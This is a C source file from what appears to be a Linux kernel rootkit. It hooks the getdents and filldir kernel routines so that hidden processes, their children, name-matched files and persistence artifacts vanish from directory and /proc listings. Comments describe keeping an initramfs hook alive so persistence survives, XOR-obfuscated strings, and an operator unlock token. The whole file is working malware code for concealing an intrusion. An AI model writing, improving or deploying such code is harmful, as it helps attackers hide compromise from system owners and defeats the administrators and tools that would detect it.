#include "../include/core.h"
#include "../ftrace/hook_helper.h"
#include "../include/nch_str.h"
#include "../include/hidden_pids.h"
#include "../include/hiding_stat.h"
#include "../include/hiding_directory_def.h"

#ifndef HAVE_LINUX_DIRENT
struct linux_dirent {
    unsigned long   d_ino;
    unsigned long   d_off;
    unsigned short  d_reclen;
    char            d_name[];
};
#endif

/* Compat (ia32) getdents layout on a 64-bit kernel: 32-bit fields, d_name at
 * offset 10. The 64-bit `struct linux_dirent` must never parse this buffer. */
struct nch_dirent32 {
    u32 d_ino;
    u32 d_off;
    u16 d_reclen;
    char d_name[];
} __attribute__((packed));

/* Name checks run under inode->i_lock (hidden_inodes) and from <4.17
 * filldir kprobe context. Never probe the token synchronously here;
 * hiding_stat refreshes the cached view from its 1 Hz work item. */
#define nch_unlock_query() nch_unlock_cached_state()

static asmlinkage long (*orig_getdents64)(const struct pt_regs *);
static asmlinkage long (*orig_getdents64_ia32)(const struct pt_regs *);
static asmlinkage long (*orig_getdents)(const struct pt_regs *);
static asmlinkage long (*orig_getdents_ia32)(const struct pt_regs *);


notrace bool nch_should_hide_name(const char *name)
{
    int i, pid;

    if (!name)
        return false;

    /* Persistence artifacts and tmpfs trigger files: .cache_* prefix plus
     * the four explicit hook/service names. Unlock token makes them visible
     * for operator cleanup, matching the stat layer. */
    if (nch_is_artifact_name(name))
        return !nch_unlock_query();
    /* zz-netcore must stay discoverable by run-parts/update-initramfs while
     * armed, or update-initramfs regenerates a clean image and persistence
     * is lost. Everyone else sees it hidden. */
    if (nch_is_zz_netcore(name))
        return !nch_zz_netcore_visible() && !nch_unlock_query();


    if (!nch_unlock_query()) {
        for (i = 0; nch_patterns[i] != NULL; i++) {
            if (ci_contains(name, nch_patterns[i]))
                return true;
        }
    }

    if (kstrtoint(name, 10, &pid) < 0)
        return false;

    if (is_hidden_pid(pid) || is_child_pid(pid) || pid_is_thread(pid))
        return true;

    return false;
}

enum nch_dirent_layout {
    NCH_DENT64,      /* struct linux_dirent64: d_name at 19 (both ABIs) */
    NCH_DENT_X64,    /* struct linux_dirent: unsigned long ino/off, name at 18 */
    NCH_DENT_IA32,   /* compat dirent: u32 ino/off, name at 10 */
};

static notrace long filter_dirents(void __user *user_dir, long n,
                                   enum nch_dirent_layout layout)
{
    char *kernel_buf, *filtered_buf;
    long offset = 0, new_offset = 0, result = n;

    if (n <= 0)
        return n;

    kernel_buf = kmalloc(n, GFP_KERNEL);
    if (!kernel_buf)
        return -ENOMEM;

    if (copy_from_user(kernel_buf, user_dir, n)) {
        kfree(kernel_buf);
        return -EFAULT;
    }

    filtered_buf = kzalloc(n, GFP_KERNEL);
    if (!filtered_buf) {
        kfree(kernel_buf);
        return -ENOMEM;
    }

    while (offset < result) {
        const char *entry = kernel_buf + offset;
        unsigned int hdr;
        unsigned short reclen;
        char namebuf[256];
        size_t maxlen;

        if (layout == NCH_DENT64) {
            struct linux_dirent64 *d;
            hdr = (unsigned int)offsetof(struct linux_dirent64, d_name);
            if (offset + hdr > result)
                break;
            d = (struct linux_dirent64 *)entry;
            reclen = d->d_reclen;
            if (reclen < hdr + 1 || offset + (long)reclen > result)
                break;
            maxlen = (size_t)(reclen - hdr);
            if (maxlen > sizeof(namebuf) - 1)
                maxlen = sizeof(namebuf) - 1;
            memcpy(namebuf, d->d_name, maxlen);
        } else if (layout == NCH_DENT_X64) {
            /* syscall 78 on x86_64: unsigned long d_ino/d_off, then
             * u16 d_reclen at 16 and d_name at 18. Parsing this buffer
             * with the compat layout corrupts every listing. */
            struct linux_dirent *d;
            hdr = (unsigned int)offsetof(struct linux_dirent, d_name);
            if (offset + hdr > result)
                break;
            d = (struct linux_dirent *)entry;
            reclen = d->d_reclen;
            if (reclen < hdr + 1 || offset + (long)reclen > result)
                break;
            maxlen = (size_t)(reclen - hdr);
            if (maxlen > sizeof(namebuf) - 1)
                maxlen = sizeof(namebuf) - 1;
            memcpy(namebuf, d->d_name, maxlen);
        } else {
            struct nch_dirent32 *d;
            hdr = 10;
            if (offset + hdr > result)
                break;
            d = (struct nch_dirent32 *)entry;
            reclen = d->d_reclen;
            if (reclen < hdr + 1 || offset + (long)reclen > result)
                break;
            maxlen = (size_t)(reclen - hdr);
            if (maxlen > sizeof(namebuf) - 1)
                maxlen = sizeof(namebuf) - 1;
            memcpy(namebuf, d->d_name, maxlen);
        }
        namebuf[maxlen] = 0;

        if (!nch_should_hide_name(namebuf)) {
            if (new_offset + reclen <= n) {
                memcpy(filtered_buf + new_offset, entry, reclen);
                new_offset += reclen;
            }
        }

        offset += reclen;
    }

    if (clear_user(user_dir, result)) {
        kfree(kernel_buf);
        kfree(filtered_buf);
        return -EFAULT;
    }

    if (new_offset > 0 && copy_to_user(user_dir, filtered_buf, new_offset)) {
        kfree(kernel_buf);
        kfree(filtered_buf);
        return -EFAULT;
    }

    kfree(kernel_buf);
    kfree(filtered_buf);
    return new_offset;
}

/* If every entry in a chunk was hidden, 0 would look like EOF to userspace
 * even though the directory has more entries. Fetch the next chunk instead
 * (bounded, so a pathological directory cannot spin here). */
static notrace asmlinkage long hook_getdents64(const struct pt_regs *regs)
{
    long res = orig_getdents64(regs);
    int tries;

    for (tries = 0; tries < 32 && res > 0; tries++) {
        long kept = filter_dirents((void __user *)regs->si, res, NCH_DENT64);
        if (kept != 0)
            return kept;
        res = orig_getdents64(regs);
    }
    return res > 0 ? 0 : res;
}

static notrace asmlinkage long hook_getdents(const struct pt_regs *regs)
{
    long res = orig_getdents(regs);
    int tries;

    for (tries = 0; tries < 32 && res > 0; tries++) {
        /* syscall 78 from the x64 table: unsigned long fields */
        long kept = filter_dirents((void __user *)regs->si, res, NCH_DENT_X64);
        if (kept != 0)
            return kept;
        res = orig_getdents(regs);
    }
    return res > 0 ? 0 : res;
}

static notrace asmlinkage long hook_getdents64_compat(const struct pt_regs *regs)
{
    long res = orig_getdents64_ia32(regs);
    if (res <= 0) return res;
    /* ia32 ABI: fd=bx, buffer=cx, count=dx — the buffer is cx, not bx. */
    return filter_dirents((void __user *)regs->cx, res, NCH_DENT64);
}

static notrace asmlinkage long hook_getdents_compat(const struct pt_regs *regs)
{
    long res = orig_getdents_ia32(regs);
    if (res <= 0) return res;
    return filter_dirents((void __user *)regs->cx, res, NCH_DENT_IA32);
}

#if LINUX_VERSION_CODE >= KERNEL_VERSION(4,17,0)
static struct ftrace_hook hooks[] = {
    HOOK("__x64_sys_getdents64", hook_getdents64, &orig_getdents64),
    HOOK("__x64_sys_getdents",   hook_getdents,   &orig_getdents),
    HOOK("__ia32_sys_getdents64", hook_getdents64_compat, &orig_getdents64_ia32),
    HOOK("__ia32_sys_getdents",   hook_getdents_compat,   &orig_getdents_ia32),
    HOOK("__ia32_compat_sys_getdents", hook_getdents_compat, &orig_getdents_ia32),
};
#else
/*
 * <4.17 kprobe backend — FILLDIR-LEVEL SUPPRESSION (v8.7 P6/F1).
 *
 * The ftrace-style bodies above (orig(regs) + filter_dirents with
 * kmalloc/copy_*_user) CANNOT run from the kprobe pre_handler: int3
 * context has IRQs off + preempt disabled — any sleeping call
 * might_sleep-WARNs (taints; fails C11) and can deadlock on i_rwsem.
 * Instead hook the kernel-internal filldir callbacks: the name arg is
 * KERNEL memory (regs->si — arg2 of (ctx, name, namlen, ...)), zero
 * user access, nothing sleeping.
 *
 *   hide  -> return NCH_HIDE_ZERO: trampoline points regs->ip at
 *            nch_skip_zero; filldir's caller sees 0 ("entry written,
 *            continue") so the entry never lands in the buffer and
 *            the readdir loop goes on.
 *   pass  -> return 0 (run the original filldir).
 *
 * Verified against v4.4.302 fs/readdir.c: filldir(:186)/filldir64(:265)
 * both static, name = arg2. compat_filldir lives in fs/compat.c;
 * fh_install_hooks_optional skips it quietly where absent.
 * This also covers /proc pid-name hiding (filldir is the single
 * choke point for both directory and /proc listings).
 */
static int hook_filldir64_kp(struct pt_regs *regs)
{
    return nch_should_hide_name((const char *)regs->si) ? NCH_HIDE_ZERO : 0;
}

static int hook_filldir_kp(struct pt_regs *regs)
{
    return nch_should_hide_name((const char *)regs->si) ? NCH_HIDE_ZERO : 0;
}

static int hook_filldir_compat_kp(struct pt_regs *regs)
{
    return nch_should_hide_name((const char *)regs->si) ? NCH_HIDE_ZERO : 0;
}

static struct ftrace_hook hooks[] = {
    HOOK("filldir64",      hook_filldir64_kp,      NULL),
    HOOK("filldir",        hook_filldir_kp,         NULL),
    HOOK("compat_filldir", hook_filldir_compat_kp,  NULL),
};
#endif

int __init hiding_directory_init(void)
{
    /* SMP safety: pre-decode XOR strings in single-threaded init */
    (void)nch_paf_3(); (void)nch_paf_4();
    (void)nch_paf_5(); (void)nch_paf_6();
#if LINUX_VERSION_CODE >= KERNEL_VERSION(4,17,0)
    return fh_install_hooks_optional(hooks, ARRAY_SIZE(hooks));
#else
    /* filldir variants differ per kernel (compat_filldir may be
     * absent/inlined) — skip missing symbols quietly. */
    return fh_install_hooks_optional(hooks, ARRAY_SIZE(hooks));
#endif
}

void hiding_directory_exit(void)
{
    fh_remove_hooks(hooks, ARRAY_SIZE(hooks));
}
